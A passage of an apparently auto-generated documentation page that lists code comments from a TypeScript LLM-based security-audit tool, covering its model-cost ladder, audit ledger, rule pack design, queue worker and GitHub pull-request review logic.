//   failed that test, fell through to the truncation rule below because it
```

**Line 80** 

```
//   mentioned a token limit, and was classified 'truncated' - which is
```

**Line 81** 

```
//   FATAL. The JSON-mode fallback silently stopped running for that case.
```

**Line 82** 

```
//
```

**Line 83** 

```
//   The same class of dependency was found in JSON_MODE_INSTRUCTION an
```

**Line 84** 

```
//   hour earlier. Twice is a pattern, so this asks the error what it IS
```

**Line 85** 

```
//   rather than reading its prose.
```

**Line 86** 

```
//
```

**Line 87** 

```
//   Note this must come before the truncation rule: a shape failure that
```

**Line 88** 

```
//   merely MENTIONS the token limit as a likely cause is still a guess,
```

**Line 89** 

```
//   and it should still be retried. A real truncation - finish_reason
```

**Line 90** 

```
//   'length' - throws a plain Error without this flag, so it still lands
```

**Line 91** 

```
//   on the fatal rule below, which is right: retrying with the same
```

**Line 92** 

```
//   ceiling would truncate again and bill for the privilege.
```

**Line 99** 

```
// Truncation already carries its own actionable message.
```

**Line 156** 

```
// A 4xx that is none of the above is a complaint about this request's SHAPE:
```

**Line 157** 

```
// the schema, the parameters, or the message layout. That is recoverable.
```

**Line 162** 

```
// OURS OR THEIRS? THE MESSAGE MUST NOT GUESS.
```

**Line 163** 

```
//   shapeError() is raised by our own parser, with status 400, when the
```

**Line 164** 

```
//   provider answered but not in a usable shape. classifyAuditError then
```

**Line 165** 

```
//   wrapped our own wording in `(provider said: "...")` - so a real run
```

**Line 166** 

```
//   printed `provider said: "Model returned a malformed report."`, which
```

**Line 167** 

```
//   the provider never said.
```

**Line 168** 

```
//
```

**Line 169** 

```
//   That is worse than terse. It sends whoever is debugging to the
```

**Line 170** 

```
//   provider's dashboard looking for an error that is not there, when
```

**Line 171** 

```
//   the fault is in this repository.
```

**Line 172** 

```
// The ours-or-theirs split now happens above, on the flag. By here the
```

**Line 173** 

```
// error came from the provider, so quoting it as the provider's words is
```

**Line 174** 

```
// accurate.
```

**Line 178** 

```
// THE BRACES ABOVE ARE LEAD-BEARING, and adding the check without them was
```

**Line 179** 

```
// a real bug caught by the two tests below. The outer `if` had no braces,
```

**Line 180** 

```
// so the nested `if` became its only statement and this line became
```

**Line 181** 

```
// unreachable - every unclassified error would have been reported as
```

**Line 182** 

```
// 'request', which is the one kind that is RETRIED. A network failure or a
```

**Line 183** 

```
// bad key would have been asked a second time and billed twice.
```

## src/server/06-ai/ladder.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  6.1  MODEL LADDER - the cheapest model that suits this payload
 * ===========================================================================
 *
 *  THE PROBLEM
 *    Three models are available at wildly different prices. Opus costs roughly
 *    100x qwen-flash's input rate and 60x its output rate. Using one model for
 *    everything means either overpaying constantly or under-serving big jobs.
 *
 *  THE FORMULA
 *
 *      tier = floor( log10( chars / LADDER_BASE_CHARS ) )      clamped
 *
 *    The default ladder is a SINGLE tier, qwen-plus, so every file gets the
 *    same model worth shipping analysis on (see 6.1.1 for why not qwen-flash).
 *    The formula matters once you configure more than one tier. With a two-tier
 *    "qwen-plus,qwen-max" ladder and the default 2,000-character base:
 *      under 20,000 chars  ->  tier 0  ->  qwen-plus
 *      over  20,000 chars  ->  tier 1  ->  qwen-max
 *
 *  WHY LOGARITHMIC AND NOT LINEAR
 *    Difficulty does not grow the way size grows. A 2 KB file and a 20 KB file
 *    are both "small" next to a 200 KB one. Spacing tiers by ORDERS OF
 *    MAGNITUDE means each rung covers a range ten times wider than the one
 *    below, so the expensive rung is reached rarely BY CONSTRUCTION rather
 *    than because someone guessed a threshold and tuned it.
 *
 *  WHY THE CHEAP MODEL GETS THE *SMALL* FILES (this looks backwards)
 *    Every audit emits a full report, so OUTPUT tokens are near-fixed per
 *    call. Total cost is therefore driven by the NUMBER of calls, not their
 *    size - and small files are the overwhelming majority of calls in any real
 *    repository. Putting the expensive model on small files puts it on most of
 *    the bill: measured at 12x worse on a realistic repo.
 *
 *    (If your workload were only a handful of very large files, the opposite
 *    ordering would be correct. Both answers are right for their own
 *    workload; knowing which one you have is the skill.)
 *
 *  BIG-O
 *    O(1). One logarithm, not a scan - which is exactly why log10 was chosen
 *    over walking a list of thresholds.
 *
 *  EDIT THIS FILE WHEN
 *    - you want a different set of tiers (set MODEL_LADDER in .env)
 *    - the spacing between tiers should change (LADDER_BASE_CHARS)
 */
```

**Line 51** 

```
// ---------------------------------------------------------------------------
```

**Line 52** 

```
// 6.1.1  Build the ladder from configuration
```

**Line 53** 

```
// ---------------------------------------------------------------------------
```

**Line 54** 

```
// qwen-plus by default, NOT qwen-flash. The old default led with qwen-flash on
```

**Line 55** 

```
// small files, and that is the weakest tier: on the 100-case corpus it measured
```

**Line 56** 

```
// ~54% precision (1.3) - a coin flip that produced shallow, sometimes
```

**Line 57** 

```
// malformed-JSON reads on exactly the small source files most repos are made
```

**Line 58** 

```
// of. qwen-plus is the floor worth shipping analysis on; a single strong tier
```

**Line 59** 

```
// beats a ladder that starts dumb. It stays qwen-only - a Claude tier is one
```

**Line 60** 

```
// call away in cost terms, so it is opt-in through MODEL_LADDER rather than a
```

**Line 61** 

```
// default anyone pays for by accident. Widen it back to a size-graded ladder
```

**Line 62** 

```
// (e.g. "qwen-plus,qwen-max") in .env when a workload wants one.
```

**Line 64** 

```
// Apply the region suffix - see the bug described in 1.3.
```

**Line 66** 

```
// A tier whose provider has no key would fail every request that reached it.
```

**Line 71** 

```
// ---------------------------------------------------------------------------
```

**Line 72** 

```
// 6.1.2  Pick a tier
```

**Line 73** 

```
// ---------------------------------------------------------------------------
```

**Line 74** 

```
/**
 * The cheapest ladder tier suited to a payload of this size.
 * Falls back to the configured operator model if the ladder ended up empty.
 */
```

**Line 88** 

```
/** Ladder thresholds, for display: the payload size at which each tier starts. */
```

## src/server/06-ai/ledger.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  6.10  THE AUDIT LEDGER - what the pipeline did, recorded as it happens
 * ===========================================================================
 *
 *  THE GAP THIS FILLS
 *    A stored report says what was found. It does not say what LOOKED. Four
 *    detectors can contribute, and afterwards nothing distinguishes:
 *
 *      the dependency scan ran and the lockfile was clean
 *      the dependency scan was switched off
 *      there was no lockfile to scan
 *      the dependency scan errored and the audit continued without it
 *
 *    All four produce a report with no dependency findings. Only one of them
 *    means the dependencies are fine.
 *
 *    That is 3.17's rule - "a check that did not run must never look like a
 *    check that passed" - applied to the audit pipeline rather than to a
 *    host. It was worth stating there and it is worth enforcing here.
 *
 *  WHY IT IS COLLECTED IN MEMORY AND WRITTEN ONCE
 *    runAudit has no database. It is called by the route, the queue worker,
 *    the batch endpoint and the webhook, and two of those run where there may
 *    be no connection at all. So the pipeline BUILDS a ledger and hands it
 *    back with the report; whoever persists the inspection persists the
 *    ledger in the same transaction, or nobody does.
 *
 *    That also keeps the ordering honest. Steps are appended as they finish,
 *    so step_no is the real sequence rather than a number somebody assigned
 *    afterwards from memory.
 *
 *  IT MUST NEVER BE ABLE TO FAIL AN AUDIT
 *    This is bookkeeping. An audit that succeeded and then threw while
 *    writing down that it succeeded would be the worst possible trade, so
 *    every entry point here is total: no throws, no awaits on anything that
 *    can hang, and the persistence side swallows its own errors.
 *
 *  EDIT THIS FILE WHEN
 *    - a new pipeline stage exists (add it here AND to ck_step_stage in 200)
 */
```

**Line 43** 

```
/** Which part of the pipeline. Mirrors ck_step_stage in migration 200. */
```

**Line 53** 

```
/**
 * What happened, and the distinction that justifies the whole table.
 *
 *   ran      executed, and produced `found` findings
 *   off      a setting disables it, and `reason` names the setting
 *   skipped  it did not apply here, e.g. no lockfile in this payload
 *   failed   it tried and errored; the audit continued without it
 *
 * "off" and "skipped" are deliberately separate. One is a decision somebody
 * made and can reverse; the other is a property of this payload.
 */
```

**Line 69** 

```
/** Required for anything other than "ran" - see ck_step_reason_present. */
```

**Line 73** 

```
/** Small, structured, and safe to show an operator. Never the payload. */
```

**Line 77** 

```
/**
 * A ledger under construction.
 *
 * Deliberately not a class. It is passed through four call sites and a plain
 * array with two helpers is easier to reason about than an object with
 * lifecycle, and impossible to leave in a half-built state.
 */
```

**Line 90** 

```
/**
 * Record a step that ran.
 *
 * `found` is the count BEFORE merging, which is the number that cannot be
 * recovered from the stored report afterwards: once the merge in 6.5 drops a
 * model finding that duplicates a scanner's, the report shows the survivor
 * and nothing shows that two detectors saw it. That overlap is exactly what
 * phase 11 wants to reason about, and this is where it becomes recoverable.
 */
```

**Line 109** 

```
/** Record a step that did not run, and why. The reason is not optional. */
```

**Line 120** 

```
/**
 * Time a step and record it, whatever it does.
 *
 * WHY THE FAILURE PATH RETURNS RATHER THAN RETHROWS
 *   Every detector in this pipeline is optional to the audit's success. The
 *   model call is not - it has its own error handling in 6.5 and does not go
 *   through here. For the rest, a detector that throws should cost its own
 *   findings and nothing else, and the ledger should say so out loud instead
 *   of the report quietly containing less.
 */
```

**Line 154** 

```
/**
 * A one-line summary per step, for the banner, a log line, or an operator
 * who wants the shape of a run without opening the database.
 */
```

**Line 164** 

```
// `found` is a count, and it counts a different thing per stage. The
```

**Line 165** 

```
// rules step selected rules; calling those "findings" in a line an
```

**Line 166** 

```
// operator reads would be a small lie in a product whose whole argument
```

**Line 167** 

```
// is that it does not tell small lies.
```

## src/server/06-ai/providers.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  6.4  PROVIDER CLIENTS - one connection per provider, built once
 * ===========================================================================
 *
 *  WHY BOTH CLIENTS EXIST WHENEVER THEIR KEY DOES
 *    Not just the one named by AI_PROVIDER. The model ladder (6.1) can span
 *    both providers within a single session, so the provider that is not
 *    primary still has to be reachable. Dispatch follows the MODEL, not a
 *    global setting.
 *
 *  QWEN SPEAKS THE OPENAI WIRE FORMAT
 *    The base URL is the only Alibaba-specific piece, which is why the OpenAI
 *    SDK can talk to it unchanged.
 */
```

**Line 21** 

```
/**
 * Clients are built ON FIRST USE, not at import time.
 *
 * The old version built them while this module was being imported, which
 * froze both the key and the base URL at whatever they were the moment the
 * import graph was first walked. Two consequences:
 *
 *   - importing this module did work, breaking the rule the rest of this
 *     codebase follows and that startup.test.ts pins down
 *   - a test that sets QWEN_BASE_URL in its setup got a client pointed at the
 *     old value, and failed with a message naming a variable that was in fact
 *     correctly set
 *
 * Building lazily costs one null check and makes the module honest.
 */
```

**Line 54** 

```
/** Drop the cached clients. For tests that change provider configuration. */
```

## src/server/06-ai/rules.ts

[Back to top](#table-of-contents)

**Line 1** (kept in code)

```
/**
 * ===========================================================================
 *  6.9  THE RULE PACK - what the model is told before it reads anything
 * ===========================================================================
 *
 *  RESUME(rulepack-effect) BLOCKED
 *    Whether this pack actually improves precision has never been measured.
 *    The --no-rules switch exists so the claim can be tested rather than
 *    assumed:
 *
 *        npm run evaluate -- --model
 *        npm run evaluate -- --model --no-rules
 *
 *    Compare the precision lower bounds. IF THE PACK DOES NOT MOVE THEM IT
 *    IS COSTING TOKENS FOR NOTHING AND SHOULD BE CUT - that is the honest
 *    outcome, not a failure. Needs a provider key.
 *
 *  WHAT THIS IS FOR
 *    The model already knows what SQL injection is. Repeating the definition
 *    buys nothing. What it does NOT reliably know is when something is NOT a
 *    finding: that a parameterised query is the fix rather than the bug, that
 *    SHA-256 over a server-generated token is correct, that a handler with no
 *    inline guard usually has one applied centrally where the excerpt cannot
 *    show it.
 *
 *    So every rule in rules/corpus.json carries a `notFinding` field, and it
 *    is the reason the corpus exists. The model's weakness is over-reporting,
 *    not failing to look, and precision is what decides whether anybody keeps
 *    the tool switched on.
 *
 *  ===========================================================================
 *  CAG OR RAG: THE DECISION, WITH THE NUMBER THAT MAKES IT
 *  ===========================================================================
 *
 *    RAG   retrieve the few rules most relevant to this file, usually by
 *          embedding both and comparing vectors, and send only those.
 *    CAG   put the whole pack in the prompt every time and let prompt
 *          caching absorb the repetition.
 *
 *  THE MEASUREMENT
 *    The entire corpus is 20 rules and about 2,450 tokens. A model with a
 *    100k context spends 2.4% of it carrying every rule there is.
 *
 *    Retrieval exists to solve "the corpus does not fit". This corpus fits
 *    thirty times over. Building retrieval here would mean adding an
 *    embedding model, a vector index, and a similarity threshold, in order
 *    to save two thousand tokens.
 *
 *  AND RETRIEVAL WOULD MAKE IT WORSE, NOT JUST UNNECESSARY
 *    Every one of these is a real cost, and none is hypothetical:
 *
 *      IT CAN MISS.        A retriever that does not surface the path
 *                          traversal rule for a file containing path
 *                          traversal loses that finding entirely. The failure
 *                          is silent - a clean report - which is the worst
 *                          failure mode a security tool has.
 *
 *      IT IS NOT STABLE.   Approximate nearest neighbour search and a
 *                          changed embedding model both move results. The
 *                          same file could be audited twice with different
 *                          rules in scope, which breaks the claim that a
 *                          re-audit is comparable to the last one - and the
 *                          whole fingerprint design in 180 rests on that.
 *
 *      IT CANNOT BE EXPLAINED. "Cosine distance 0.71" is not an answer to
 *                          "why was this rule applied and not that one". A
 *                          language match is.
 *
 *      IT ADDS A SECOND     Embeddings must be regenerated when the model
 *      THING TO KEEP        changes. A corpus embedded with one model and
 *      IN SYNC.             rules added under another rank against each
 *                          other silently. That is the same shape as the
 *                          import-time snapshot bugs in 1.1 and 6.4.
 *
 *  WHAT IS ACTUALLY DONE
 *    CAG, with a DETERMINISTIC filter on language.
 *
 *    Sending Python rules while auditing TypeScript is not merely wasteful,
 *    it is misleading: a rule about `assert` being stripped under -O invites
 *    the model to look for a Python idiom in a file that has none. Filtering
 *    by file extension is exact, instant, free, and explainable in one
 *    sentence.
 *
 *    That is retrieval in structure - select the relevant subset - with a
 *    retriever that cannot be wrong about what a .py file is.
 *
 *  WHEN TO REVISIT THIS
 *    When the pack stops fitting comfortably. A reasonable line is 20% of
 *    the smallest context in use, roughly 20k tokens or about 160 rules at
 *    the current size. Past that, retrieval starts earning its complexity -
 *    and the honest first move even then is lexical retrieval on the CWE and
 *    the language, not embeddings.
 *
 *  EDIT THIS FILE WHEN
 *    - the injected format changes
 *    - a new language needs mapping from a file extension
 */
```

**Line 106** 

```
/**
 * Where a rule's `fix` text comes from.
 *
 *  WHY THIS FIELD EXISTS
 *    It did not, and the absence was invisible because the report already
 *    LOOKED sourced: every finding carried a CWE, rendered as a link to
 *    cwe.mitre.org. That link is decoration. Nothing reads from it, and CWE
 *    classifies weaknesses rather than prescribing fixes.
 *
 *    So twenty rules told people how to change their code on no authority
 *    but the author's, under a hyperlink that implied otherwise. The
 *    remediation may well have been right; it was simply not checkable, and
 *    "trust me" is not a thing a security tool gets to say.
 *
 *  WHAT COUNTS AS A REFERENCE
 *    Normative, stable, publicly readable guidance: the OWASP Cheat Sheet
 *    Series, NIST special publications, CERT secure coding standards, CWE
 *    itself. The test beside this file pins the allowlist of hosts.
 *
 *    Deliberately excluded: training platforms, conference talks, blog
 *    posts. Often better teaching, and not standards a reviewer can be held
 *    to in a pull request.
 */
```

**Line 138** 

```
/** File languages this applies to. ["*"] means every language. */
```

**Line 144** 

```
/** At least one. See RuleReference, and `npm run refs` to check them. */
```

**Line 148** 

```
/**
 * Read once, on first use.
 *
 * Not at import time: a module that reads a file when it is loaded cannot be
 * imported by a test without that file existing, and this codebase has been
 * bitten three times by work happening at import.
 */
```

**Line 163** 

```
// A missing or malformed corpus degrades to no rules rather than
```

**Line 164** 

```
// stopping an audit. The rules improve precision; they are not required
```

**Line 165** 

```
// for the audit to be worth running.
```

**Line 174** 

```
/** Reset the cache. Tests only. */
```

**Line 179** 

```
/**
 * File extension to the language tag the corpus uses.
 *
 * An unknown extension yields null, which selects only the universal rules.
 * That is the right default: a rule that claims to apply to a language it
 * was never written for is worse than a rule that stays quiet.
 */
```

**Line 203** 

```
/** Ceiling on the rendered pack, so it cannot crowd out the code. */
```

**Line 207** 

```
/** Roughly four characters per token. Close enough for a budget check. */
```

**Line 222** 

```
// ORDERING MATTERS ONLY WHEN THE BUDGET BITES.
```

**Line 223** 

```
//   Universal rules last, because they are the broadest and the most
```

**Line 224** 

```
//   likely to be already understood. If something has to be dropped, drop
```

**Line 225** 

```
//   the general advice before the language-specific rule that the model is
```

**Line 226** 

```
//   least likely to know.
```

**Line 246** (kept in code)

```
/**
 * REFERENCES ARE DELIBERATELY NOT SENT TO THE MODEL.
 *
 *   They are for the person reading the report, who may want to check the
 *   advice against a standard. The model gains nothing from a URL it cannot
 *   fetch, and every rule shipped with one would add tokens to every audit
 *   for no change in output.
 *
 *   That matters more than usual right now: RESUME(rulepack-effect) at the
 *   top of this file records that the pack's benefit has never been
 *   measured. Growing the pack before measuring it would make the
 *   comparison harder to read, not easier.
 */
```

**Line 269** 

```
/**
 * The block appended to the system instruction.
 *
 * Returns an empty string when there is nothing to add, so the caller can
 * concatenate unconditionally without producing a dangling heading.
 */
```

**Line 290** 

```
/** Whether the pack is switched on. Off means audits behave exactly as before. */
```

**Line 295** 

```
/**
 * The rules for one payload, rendered and ready to append.
 *
 * The switch exists so the evaluation harness can run the same corpus with
 * and without the pack. A change that is asserted to improve precision but
 * never measured is a change nobody can defend.
 */
```

## src/server/06-ai/worker.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  6.6  THE AUDIT WORKER - what actually runs a queued job
 * ===========================================================================
 *
 *  WHY THIS IS NOT INSIDE THE ROUTE
 *    The route's job ends when the work is accepted. This is what happens
 *    afterwards, possibly on a different process, certainly at a different
 *    time, and possibly more than once - a job that failed halfway is retried,
 *    so this code must be safe to run twice on the same input.
 *
 *  THE ORDER MATTERS, AND IT IS THE SAME ORDER AS THE SYNCHRONOUS ROUTE
 *      1. cache        - already answered? then nothing is spent
 *      2. budget       - claim worst case, atomically
 *      3. provider     - the only slow part
 *      4. record       - inspection and weaknesses, in one transaction
 *      5. settle       - charge what it really cost
 *
 *    Steps 2 and 5 must bracket step 3 whatever happens in between. A hold
 *    that is never settled or released is money the ceiling loses for ever,
 *    and a queue is where that goes unnoticed longest - nobody is watching a
 *    background job the way they watch a request.
 *
 *  WHY A FAILURE THROWS
 *    Throwing is how pg-boss learns a job failed, which is what triggers the
 *    retry with backoff. Catching and returning quietly would mark the job
 *    complete and lose the work silently.
 *
 *  EDIT THIS FILE WHEN
 *    - the steps a queued audit performs change
 *    - a second kind of job needs a worker (a scanner run, in Phase 5)
 */
```

**Line 44** 

```
/** Run one queued audit. Throws to fail the job and earn a retry. */
```

**Line 50** 

```
// Not a transient failure: retrying in twenty seconds will not create
```

**Line 51** 

```
// budget. Recorded and dropped rather than retried into the ground.
```

**Line 59** 

```
// The cache check happens AFTER the claim, unlike the synchronous route.
```

**Line 60** 

```
// By the time a queued job runs, an earlier job in the same batch may have
```

**Line 61** 

```
// audited an identical file - twenty copies of a config file in one folder
```

**Line 62** 

```
// is not unusual. Releasing an unused hold is cheap; paying twice is not.
```

**Line 84** 

```
// Rethrow: pg-boss retries with backoff. A wrong API key will burn its
```

**Line 85** 

```
// three attempts and stop, which is the correct amount of persistence.
```

**Line 117** 

```
// The provider has already been PAID. Charge the budget before rethrowing,
```

**Line 118** 

```
// or the retry pays a second time for work the first attempt completed.
```

**Line 124** 

```
/**
 * Start consuming. Called once at startup.
 *
 * WHY THE WORKER RUNS IN THE SAME PROCESS AS THE SERVER
 *   A separate worker process is the textbook shape and is right at scale.
 *   Here it would double the deployment - two services to start, supervise
 *   and keep on the same version - to separate two things that share a
 *   database and a code path.
 *
 *   The cost is honest: a batch running flat out competes with request
 *   handling for the same event loop. With localConcurrency of one and a
 *   workload measured in tens of jobs an hour, that is not a real contention
 *   problem, and splitting them later is a deployment change rather than a
 *   rewrite. Worth writing down so the decision is visible.
 */
```

## src/server/06-github/client.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  6.6  GITHUB - telling the reviewer what was found
 * ===========================================================================
 *
 *  WHY 06, AND WHY A SIBLING OF 06-ai
 *    It needs configuration (01), the database (02) and the detectors (03),
 *    and it must be usable by the routes (07). That places it at 06.
 *
 *    06-ai and 06-github are siblings and neither imports the other, the same
 *    arrangement as 02-data and 02-observability. The reason is the same:
 *    posting a comment must not depend on the model, and calling the model
 *    must not depend on GitHub being reachable.
 *
 *  WHY A TOKEN AND NOT A GITHUB APP
 *    A GitHub App is the better long-term answer. It gets short-lived
 *    installation tokens, its own identity in the UI, and access to the
 *    Checks API, which is the only way to produce the "checks" panel with
 *    inline annotations.
 *
 *    It also needs an App registration, a private key, RS256 JWT signing, an
 *    installation lookup and a token exchange before a single comment can be
 *    posted. That is a large amount of machinery to stand between this
 *    project and its first working review.
 *
 *    A fine-grained personal access token reaches everything used here:
 *    pull request review comments, which ARE inline annotations on changed
 *    lines, and commit statuses, which produce the green tick or red cross
 *    on the pull request. The visible result is nearly the same and the
 *    setup is one screen.
 *
 *    The trade is honest and worth stating: a token acts as a PERSON, so
 *    comments appear under your name, and it does not expire on its own. An
 *    App would be the right upgrade before anybody else used this.
 *
 *  WHAT IT NEVER DOES
 *    It has no write access to code. It posts comments and statuses. A
 *    security tool with permission to push to the repository it audits is a
 *    supply chain risk wearing a helpful face.
 *
 *  EDIT THIS FILE WHEN
 *    - you move to a GitHub App (replace token() with an installation token)
 *    - you need an endpoint this does not wrap
 */
```

**Line 50** 

```
/**
 * A FUNCTION, not a constant, for the reason this codebase has now learned
 * four times: a module-level read of process.env freezes at import, which
 * makes the module untestable and silently ignores a later setting.
 */
```

**Line 89** 

```
// The explicit version header. Without it GitHub serves whatever is
```

**Line 90** 

```
// current, so a future API change alters this code's behaviour with
```

**Line 91** 

```
// no commit here to explain it.
```

**Line 103** 

```
// The response body carries GitHub's own explanation, which is far more
```

**Line 104** 

```
// useful than the status alone - "Validation Failed" plus a field name
```

**Line 105** 

```
// beats a bare 422 when a comment lands on a line not in the diff.
```

**Line 113** 

```
// 204 No Content has no body to parse.
```

**Line 123** 

```
/** Line in the file as it exists AFTER the change. */
```

**Line 128** 

```
/**
 * Post one review carrying every comment, rather than one comment at a time.
 *
 * Three reasons, and the third is the one that bites:
 *
 *   - a reviewer gets one notification instead of twenty
 *   - it is one API call, so it cannot half-succeed and leave a partial
 *     review that the next run duplicates
 *   - GitHub rate-limits secondary requests aggressively, and a burst of
 *     individual comment calls is exactly the shape it throttles
 *
 * event is COMMENT rather than REQUEST_CHANGES. A tool that blocks a merge on
 * its own judgement will be removed the first time it is wrong, and this one
 * publishes its own false-positive rate, so it is in no position to insist.
 * The commit status carries the pass or fail signal instead, where a human
 * can decide whether it is required.
 */
```

**Line 167** 

```
/**
 * The tick or cross on the pull request.
 *
 * The context string is the status's identity: posting again with the same
 * context REPLACES the previous one rather than adding a second. Without a
 * stable context every push would leave another row of results behind.
 */
```

**Line 183** 

```
// GitHub truncates at 140 characters and does not say so.
```

**Line 190** 

```
/** The unified diff for a pull request, for 3.12 to parse. */
```

**Line 204** 

```
// A different accept header on the same endpoint returns the diff
```

**Line 205** 

```
// itself rather than JSON about it. Not a separate route.
```

**Line 221** 

```
/** File contents at a specific commit. */
```

**Line 246** 

```
// A file that cannot be read is skipped, not fatal: one unreadable file
```

**Line 247** 

```
// must not lose the findings from the others in the same pull request.
```

## src/server/06-github/pull-request.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  6.8  PULL REQUESTS - auditing before the merge, not after it
 * ===========================================================================
 *
 *  WHY NOT push
 *    A push event on the default branch arrives AFTER the change has been
 *    merged. Reporting a committed credential at that point is still useful,
 *    but the moment to have said it was while somebody could still decide
 *    not to merge. A pull request is that moment.
 *
 *  WHY THE WHOLE FILE IS AUDITED AND ONLY THE DIFF IS ANNOTATED
 *    Context decides whether something is a vulnerability. A concatenated
 *    query on line 12 may be safe because line 400 validates the input, and
 *    a model shown only the changed hunk cannot know that. So the model gets
 *    the whole file.
 *
 *    Comments then go only on lines this pull request touched (3.12), because
 *    a reviewer who opens a one-line change and finds forty comments about
 *    code they did not write stops reading all of them.
 *
 *  WHY THIS RUNS INLINE RATHER THAN THROUGH THE QUEUE
 *    The push path enqueues, because nobody is waiting and the work should
 *    be spread out. Here somebody IS waiting: a pull request with no result
 *    yet is a pull request that gets merged without one.
 *
 *    The budget still applies. This calls the same audit path the route does,
 *    with a hold taken and settled around it - the defect the push webhook
 *    had is not reintroduced here by copying it.
 *
 *  EDIT THIS FILE WHEN
 *    - you want to react to more pull request actions
 *    - the file cap or extension list changes
 */
```

**Line 50** 

```
/** A cap, because a 300-file pull request must not become 300 model calls. */
```

**Line 61** 

```
/** Which actions are worth auditing. */
```

**Line 65** 

```
// "synchronize" is GitHub's name for "the author pushed more commits".
```

**Line 66** 

```
// Skipping it would mean auditing the first version of a pull request and
```

**Line 67** 

```
// then never looking again, which is worse than not looking at all: the
```

**Line 68** 

```
// green tick would refer to code that is no longer there.
```

**Line 83** 

```
// Tell the reviewer something is happening. A pull request that sits with
```

**Line 84** 

```
// no status looks like a tool that is not installed.
```

**Line 101** 

```
// The whole file at the HEAD of the pull request, not the diff. See the
```

**Line 102** 

```
// note at the top for why context matters.
```

**Line 108** 

```
// THE BUDGET. The push webhook used to skip this, and every push spent
```

**Line 109** 

```
// outside the monthly ceiling. Doing it here means a pull request
```

**Line 110** 

```
// cannot do the same.
```

**Line 129** 

```
// RECORD, THEN SETTLE - the same order the queue worker uses, and the
```

**Line 130** 

```
// reason is the inspection id. Settling first means the ledger entry
```

**Line 131** 

```
// cannot point at the inspection it paid for, so a spend_entry row
```

**Line 132** 

```
// exists with nothing to explain it.
```

**Line 160** 

```
// The hold must go back. Skipping this on an error path is how a
```

**Line 161** 

```
// ceiling quietly falls every time a provider times out.
```

**Line 179** 

```
// A failure to audit must not leave a "pending" status on the pull
```

**Line 180** 

```
// request for ever - that is indistinguishable from a hung tool, and it
```

**Line 181** 

```
// blocks anybody who made this check required.
```

## src/server/06-github/review.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  6.7  THE REVIEW - what a reviewer is actually shown
 * ===========================================================================
 *
 *  THE JOB IS SUBTRACTION, NOT ADDITION
 *    By the time this runs, the detectors have produced everything they can
 *    find. The value here is deciding what NOT to say, because a reviewer's
 *    attention is the scarcest thing in the system and every comment spends
 *    some of it.
 *
 *    Four filters, in order, and each removes a specific kind of noise:
 *
 *      1. INSIDE THE DIFF   a finding on code this pull request did not
 *                           touch is not this author's problem (3.12)
 *      2. NOT DISMISSED     a finding somebody already marked as a false
 *                           positive must never be raised again
 *      3. NOT ALREADY SAID  a finding whose fingerprint was reported on an
 *                           earlier commit of this same pull request has
 *                           already been seen
 *      4. WORTH A COMMENT   informational findings go in the summary, not
 *                           inline
 *
 *    Filter 2 is the one that makes the tool trustworthy. Dismissing a
 *    finding has to mean something, and a tool that re-raises it on the next
 *    push has effectively ignored the person who dismissed it.
 *
 *  WHY THE STATUS FAILS ONLY ON CERTAIN FINDINGS
 *    A committed AWS key or a package with a published advisory is
 *    mechanically verifiable. Blocking a merge on one of those is defensible
 *    to the person it blocks.
 *
 *    The model's findings are opinions, and this project measures and
 *    publishes its own precision, so it knows they are sometimes wrong.
 *    Failing a build on an opinion means the first false positive costs
 *    somebody an afternoon, and the second gets the check marked
 *    not-required for ever. Model findings are commented, not enforced.
 *
 *    That is the whole 'certain' versus 'probable' distinction from
 *    migration 180 doing real work: it decides what the tool is entitled to
 *    block.
 */
```

**Line 55** 

```
/** Severity to the marker shown at the head of a comment. */
```

**Line 69** 

```
/**
 * Fingerprints a person has dismissed, or that were already reported.
 *
 * Reads weakness_identity, which is the whole reason it exists. Without a
 * stable identity there is no way to ask "have we said this before", so
 * every push would repeat every finding and the pull request would fill with
 * the same comments.
 *
 * An absent database is not an error: the review still posts, it just cannot
 * deduplicate. Saying something twice is a smaller failure than saying
 * nothing.
 */
```

**Line 102** 

```
// The evidence label is not decoration. It tells the reader whether this is
```

**Line 103** 

```
// a fact they should act on or a suggestion they should judge, which is the
```

**Line 104** 

```
// difference between a useful comment and an argument.
```

**Line 130** 

```
// THE SUPPRESSED COUNT BELONGS HERE TOO, AND THE FIRST VERSION OMITTED IT.
```

**Line 131** 

```
//
```

**Line 132** 

```
//   A test caught this: with every finding on the changed lines already
```

**Line 133** 

```
//   dismissed, the summary said "found nothing to raise" - which is not
```

**Line 134** 

```
//   what happened. It found them and chose not to repeat them.
```

**Line 135** 

```
//
```

**Line 136** 

```
//   That is the case where the explanation matters MOST. A reviewer who
```

**Line 137** 

```
//   knows a finding was dismissed last week and sees "nothing to raise"
```

**Line 138** 

```
//   has been told the tool did not look, when in fact it looked and
```

**Line 139** 

```
//   deferred to a decision somebody already made.
```

**Line 186** 

```
/**
 * Compose and publish the review for one pull request.
 *
 * Returns what it did, so the caller can log it rather than guessing.
 */
```

**Line 212** 

```
// A file with no entry in the diff was not changed by this pull request
```

**Line 213** 

```
// at all. Everything in it is out of scope.
```

**Line 242** 

```
// ORDERED BY EXPECTED LOSS, NOT BY ARRIVAL (L.5).
```

**Line 243** 

```
//   A reviewer reads from the top and stops when they run out of
```

**Line 244** 

```
//   attention, so the order is the part of the review that decides what
```

**Line 245** 

```
//   actually gets fixed. Ranking by P(real) x impact puts the thing most
```

**Line 246** 

```
//   worth their time first, rather than whichever file the diff listed
```

**Line 247** 

```
//   first.
```

**Line 249** 

```
// INFO findings are real but not worth interrupting a review for. They
```

**Line 250** 

```
// stay in the database and in the interface.
```

**Line 268** 

```
// THE BLOCKING DECISION IS NOT THE RANKING DECISION (L.5).
```

**Line 269** 

```
//   Expected loss decides reading order. Blocking is an evidence
```

**Line 270** 

```
//   threshold, because being wrong here costs somebody else their
```

**Line 271** 

```
//   afternoon rather than a few seconds of a reader's attention. A
```

**Line 272** 

```
//   probable CRITICAL outranks a certain HIGH for attention and still must
```

**Line 273** 

```
//   not stop a build.
```

## src/server/07-routes/audit.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
